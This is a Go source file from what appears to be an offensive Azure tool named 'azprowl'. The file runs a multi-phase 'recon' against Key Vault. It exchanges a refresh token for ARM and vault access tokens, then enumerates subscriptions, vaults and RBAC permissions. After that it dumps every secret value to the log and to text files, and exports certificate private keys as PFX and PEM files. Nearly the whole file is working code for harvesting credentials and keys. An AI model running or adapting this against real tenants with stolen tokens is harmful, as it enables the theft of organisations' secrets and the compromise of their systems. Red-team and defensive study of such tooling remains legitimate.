package kv

import (
	"fmt"
	"path/filepath"
	"strings"

	"azprowl/internal/arm"
	"azprowl/internal/auth"
	"azprowl/internal/output"
	"azprowl/internal/sse"
)

// Config holds all parameters for a KV recon run.
type Config struct {
	RefreshToken string
	ClientID     string
	TenantID     string
	VaultName    string
	OutputPath   string
	KVAPIVersion string
}

// Run orchestrates Key Vault enumeration end-to-end.
// All output is streamed to logCh as human-readable lines.
func Run(cfg Config, logCh chan<- string) {

	sse.Banner(logCh, "PHASE 1 — TOKEN ACQUISITION")

	sse.Info(logCh, "Requesting ARM access token (management.azure.com)...")
	armToken, _, _, err := auth.Exchange(
		cfg.TenantID, cfg.ClientID, cfg.RefreshToken,
		"https://management.azure.com/.default",
	)
	if err != nil {
		sse.Fail(logCh, "ARM token failed: %v", err)
		return
	}
	sse.OK(logCh, "ARM token acquired. Preview: %s", auth.Preview(armToken))

	sse.Info(logCh, "Requesting Key Vault access token (vault.azure.net)...")
	kvToken, _, _, err := auth.Exchange(
		cfg.TenantID, cfg.ClientID, cfg.RefreshToken,
		"https://vault.azure.net/.default",
	)
	if err != nil {
		sse.Fail(logCh, "Key Vault token failed: %v", err)
		return
	}
	sse.OK(logCh, "Key Vault token acquired. Preview: %s", auth.Preview(kvToken))

	sse.Banner(logCh, "PHASE 2 — SUBSCRIPTION DISCOVERY")

	sub, err := arm.GetSubscription(armToken)
	if err != nil {
		sse.Fail(logCh, "Subscription discovery failed: %v", err)
		return
	}
	sse.OK(logCh, "Subscription : %s (%s)", sub.DisplayName, sub.SubscriptionID)
	sse.OK(logCh, "Tenant       : %s", sub.TenantID)

	sse.Banner(logCh, "PHASE 3 — VAULT ENUMERATION")

	sse.Info(logCh, "Enumerating Key Vaults...")
	vaults, err := arm.ListVaults(armToken, sub.SubscriptionID, cfg.VaultName)
	if err != nil {
		sse.Fail(logCh, "Vault enumeration failed: %v", err)
		return
	}
	if len(vaults) == 0 {
		sse.Warn(logCh, "No Key Vaults found.")
		return
	}
	sse.OK(logCh, "Found %d vault(s):", len(vaults))
	for _, v := range vaults {
		logCh <- fmt.Sprintf("    Vault Name       : %s", v.Name)
		logCh <- fmt.Sprintf("    Resource Group   : %s", arm.ResourceGroupFromID(v.ID))
		logCh <- fmt.Sprintf("    Location         : %s", v.Location)
		logCh <- fmt.Sprintf("    Vault URI        : %s", v.Properties.VaultURI)
		logCh <- fmt.Sprintf("    Soft Delete      : %s", arm.BoolStr(v.Properties.EnableSoftDelete))
		logCh <- fmt.Sprintf("    Purge Protection : %s", arm.BoolStr(v.Properties.EnablePurgeProtection))
		logCh <- ""
	}

	if err := output.EnsureDir(cfg.OutputPath); err != nil {
		sse.Fail(logCh, "Cannot create output directory: %v", err)
		return
	}
	sse.OK(logCh, "Output directory: %s", cfg.OutputPath)

	for _, vault := range vaults {
		vaultName := vault.Name
		vaultURI := strings.TrimRight(vault.Properties.VaultURI, "/")
		resourceGroup := arm.ResourceGroupFromID(vault.ID)

		logCh <- ""
		logCh <- strings.Repeat("=", 63)
		logCh <- "  VAULT: " + vaultName
		logCh <- strings.Repeat("=", 63)

		sse.Banner(logCh, "PHASE 4 — RBAC PERMISSIONS: "+vaultName)

		perms, err := arm.GetRBACPermissions(armToken, sub.SubscriptionID, resourceGroup, vaultName)
		if err != nil {
			sse.Fail(logCh, "RBAC check failed: %v", err)
		} else if len(perms) == 0 {
			sse.Warn(logCh, "No RBAC permissions returned.")
		} else {
			for _, p := range perms {
				logCh <- "    Actions        :"
				for _, a := range p.Actions {
					logCh <- "      - " + a
				}
				logCh <- "    NotActions     :"
				for _, a := range p.NotActions {
					logCh <- "      - " + a
				}
				logCh <- "    DataActions    :"
				for _, a := range p.DataActions {
					logCh <- "      - " + a
				}
				logCh <- "    NotDataActions :"
				for _, a := range p.NotDataActions {
					logCh <- "      - " + a
				}
			}
		}

		sse.Banner(logCh, "PHASE 5 — SECRETS: "+vaultName)

		secretNames, err := ListSecretNames(kvToken, vaultURI, cfg.KVAPIVersion)
		if err != nil {
			sse.Fail(logCh, "Secret enumeration failed: %v", err)
		} else if len(secretNames) == 0 {
			sse.Warn(logCh, "No secrets found.")
		} else {
			sse.OK(logCh, "Found %d secret(s):", len(secretNames))

			var secretLines []string
			secretLines = append(secretLines,
				"# Key Vault : "+vaultName,
				"# Retrieved : "+output.Now(),
				"",
			)

			for _, name := range secretNames {
				sr, err := GetSecret(kvToken, vaultURI, name, cfg.KVAPIVersion)
				if err != nil {
					sse.Fail(logCh, "Could not retrieve '%s': %v", name, err)
					secretLines = append(secretLines,
						"Secret Name  : "+name,
						"Value        : [RETRIEVAL FAILED - "+err.Error()+"]",
						"",
					)
					continue
				}
				ct := sr.ContentType
				if ct == "" {
					ct = "N/A"
				}
				logCh <- fmt.Sprintf("    Secret Name  : %s", name)
				logCh <- fmt.Sprintf("    Value        : %s", sr.Value)
				logCh <- fmt.Sprintf("    Enabled      : %v", sr.Attributes.Enabled)
				logCh <- fmt.Sprintf("    Expires      : %s", FormatExpiry(sr.Attributes.Exp))
				logCh <- fmt.Sprintf("    Content Type : %s", ct)
				logCh <- ""

				secretLines = append(secretLines,
					"Secret Name  : "+name,
					"Value        : "+sr.Value,
					fmt.Sprintf("Enabled      : %v", sr.Attributes.Enabled),
					"Expires      : "+FormatExpiry(sr.Attributes.Exp),
					"Content Type : "+ct,
					"",
				)
			}

			outFile := filepath.Join(cfg.OutputPath, vaultName+"-secrets.txt")
			if err := output.WriteText(outFile, strings.Join(secretLines, "\n")); err != nil {
				sse.Fail(logCh, "Could not write secrets file: %v", err)
			} else {
				sse.OK(logCh, "Secrets saved to: %s", outFile)
			}
		}

		sse.Banner(logCh, "PHASE 6 — CERTIFICATES: "+vaultName)

		certNames, err := ListCertNames(kvToken, vaultURI, cfg.KVAPIVersion)
		if err != nil {
			sse.Fail(logCh, "Certificate enumeration failed: %v", err)
			continue
		}
		if len(certNames) == 0 {
			sse.Warn(logCh, "No certificates found.")
			continue
		}
		sse.OK(logCh, "Found %d certificate(s):", len(certNames))

		for _, certName := range certNames {
			meta, err := GetCert(kvToken, vaultURI, certName, cfg.KVAPIVersion)
			if err != nil {
				sse.Fail(logCh, "Could not retrieve cert metadata '%s': %v", certName, err)
				continue
			}

			logCh <- fmt.Sprintf("    Certificate  : %s", certName)
			logCh <- fmt.Sprintf("    Thumbprint   : %s", meta.X5T)
			logCh <- fmt.Sprintf("    Enabled      : %v", meta.Attributes.Enabled)
			logCh <- fmt.Sprintf("    Valid From   : %s", FormatExpiry(meta.Attributes.Nbf))
			logCh <- fmt.Sprintf("    Expires      : %s", FormatExpiry(meta.Attributes.Exp))
			logCh <- fmt.Sprintf("    Content Type : %s", meta.Policy.SecretProperties.ContentType)

			bundle, contentType, err := GetCertBundle(kvToken, vaultURI, certName, cfg.KVAPIVersion)
			if err != nil {
				sse.Fail(logCh, "Private key export failed (secrets endpoint): %v", err)
				if meta.Cer != "" {
					cert, parseErr := ParseDERFromBase64(meta.Cer)
					if parseErr == nil {
						pemBytes := CertToPEM(cert.Raw)
						pemPath := filepath.Join(cfg.OutputPath,
							vaultName+"-"+certName+"-public-only.pem")
						if writeErr := output.WriteBinary(pemPath, pemBytes); writeErr == nil {
							sse.Warn(logCh, "Public cert (no private key) saved: %s", pemPath)
						} else {
							sse.Fail(logCh, "Public cert save failed: %v", writeErr)
						}
					}
				}
				logCh <- ""
				continue
			}

			pfxPath := filepath.Join(cfg.OutputPath, vaultName+"-"+certName+"-export.pfx")
			pemPath := filepath.Join(cfg.OutputPath, vaultName+"-"+certName+".pem")

			switch contentType {
			case "application/x-pkcs12", "":
				pfxBytes, leafCert, decodeErr := DecodePFXToLeafCert(bundle)
				if decodeErr != nil {
					sse.Fail(logCh, "PFX decode failed: %v", decodeErr)
					if len(pfxBytes) > 0 {
						if writeErr := output.WriteBinary(pfxPath, pfxBytes); writeErr == nil {
							sse.OK(logCh, "PFX saved (raw, cert parse failed): %s", pfxPath)
						}
					}
				} else {
					if writeErr := output.WriteBinary(pfxPath, pfxBytes); writeErr != nil {
						sse.Fail(logCh, "PFX save failed: %v", writeErr)
					} else {
						sse.OK(logCh, "PFX saved : %s", pfxPath)
					}
					if leafCert != nil {
						pemBytes := CertToPEM(leafCert.Raw)
						if writeErr := output.WriteBinary(pemPath, pemBytes); writeErr != nil {
							sse.Fail(logCh, "PEM save failed: %v", writeErr)
						} else {
							sse.OK(logCh, "PEM saved : %s", pemPath)
						}
					}
				}

			case "application/x-pem-file":
				if writeErr := output.WriteText(pemPath, bundle); writeErr != nil {
					sse.Fail(logCh, "PEM save failed: %v", writeErr)
				} else {
					sse.OK(logCh, "PEM saved : %s", pemPath)
				}

			default:
				rawPath := filepath.Join(cfg.OutputPath, vaultName+"-"+certName+"-raw.b64")
				sse.Warn(logCh, "Unknown content type '%s' — saving raw base64.", contentType)
				if writeErr := output.WriteText(rawPath, bundle); writeErr != nil {
					sse.Fail(logCh, "Raw save failed: %v", writeErr)
				} else {
					sse.OK(logCh, "Raw saved : %s", rawPath)
				}
			}

			logCh <- ""
		}
	}

	sse.Banner(logCh, "RECON COMPLETE — Output: "+cfg.OutputPath)
}
